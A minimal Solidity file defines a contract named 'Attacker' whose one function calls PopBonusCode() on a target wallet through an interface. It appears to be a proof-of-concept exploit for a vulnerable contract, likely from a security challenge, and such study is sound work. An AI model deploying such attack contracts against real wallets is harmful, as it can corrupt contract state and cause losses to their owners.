pragma solidity ^0.4.25;

interface IWallet {
    function PopBonusCode() external;
}

contract Attacker {
    function attack(address target) public {
        IWallet(target).PopBonusCode();
    }
}
